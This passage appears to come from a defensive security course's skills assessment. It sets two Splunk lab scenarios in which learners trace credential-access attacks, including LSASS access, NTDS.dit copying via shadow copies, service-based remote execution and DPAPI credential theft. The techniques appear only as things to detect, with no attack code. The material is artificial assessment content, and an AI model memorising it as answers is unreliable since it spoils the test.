        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>.</p>
    </div>
</div>

---
## Scenario 

On `January 29, 2024`, your SOC reports multiple **Credential Access** alerts across the internal network. An attacker first compromised a user workstation (`WS-1`), and then managed to escalate privileges and **pivot** to the domain controller (`DC01`).

Your task is to reconstruct the attack chain over a short time window, in particular by identifying:

- **The process responsible for accessing `lsass.exe`** on WS-1 (a classic indicator of credential dumping).
- **Activity on DC01** suggesting an attempt to access Active Directory secrets (for example, actions consistent with copying the AD database using built-in system mechanisms).
- **Signs of remote execution** (service creation, parent/child process chains, executed commands).
- Any activity correlated with **credential collection or exfiltration** from local artifacts (vaults, DPAPI, browsers, etc.).


<div class="card bg-light">
  <div class="card-body">
    <p class="mb-0">Time window to analyze: <b>"January 29, 2024"</b>, from <b>10:00 AM</b> to <b>2:00 PM</b>.</p>
  </div>
</div>

---

<div class="card bg-light">
  <div class="card-body">
    <p class="mb-0">
      <strong>Investigation notes:</strong><br>
      - Splunk index to use: <code>main</code><br>
      - Primary Windows event format: <code>XmlWinEventLog</code><br>
      - Useful logs include Sysmon telemetry and Windows Security logs.
    </p>
  </div>
</div>


# Skills Assessment - Part 2
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS2</code> machine. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **splunk.exe**: `C:\Program Files\Splunk\bin\splunk.exe`


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Splunk daemon can be started using the command <code>"C:\Program Files\Splunk\bin\splunk.exe" start</code>, and its web interface will be available on port <code>8000</code>.
    </div>
</div>

---

## Scenario

On `March 5, 2024`, your SOC reported multiple **Credential Access** alerts across the internal network. An attacker first compromised a user workstation (`WS-1`) and then successfully escalated privileges and **pivoted** to the domain controller (`DC01`).

Your mission is to reconstruct the attack chain within a short time window, with a focus on identifying:

- **The process responsible for accessing `lsass.exe`** on `WS-1` (a common indicator of credential dumping), especially via a suspicious binary executed from a temporary directory.
- **Activity on `DC01`** suggesting an attempt to access Active Directory secrets (for example, actions consistent with copying the AD database using built-in system mechanisms, such as Shadow Copies and accessing `NTDS.dit`).
- **Signs of remote execution** (service creation, parent/child process chains, executed commands), with special attention to a short-lived service used to launch system commands.
- Any activity correlated with **credential collection or exfiltration** from local artifacts (Credential Manager vaults, DPAPI, browsers, etc.), including evidence of memory dumping on a critical system.

<div class="card bg-light">
  <div class="card-body">
    <p class="mb-0">Time window to analyze: <b>"March 5, 2024"</b>, from <b>8:00 AM</b> to <b>9:30 AM</b>.</p>
  </div>
</div>

---

<div class="card bg-light">
  <div class="card-body">
    <p class="mb-0">
      <strong>Investigation notes:</strong><br>
      - Splunk index to use: <code>main</code><br>
      - Primary Windows event format: <code>WinEventLog</code> for Windows Security Auditing events and <code>XmlWinEventLog</code> for DPAPI debug/operational telemetry events.
<br>
      - Useful logs include Sysmon telemetry, Windows Security logs and DPAPI logs.
    </p>
  </div>
</div>


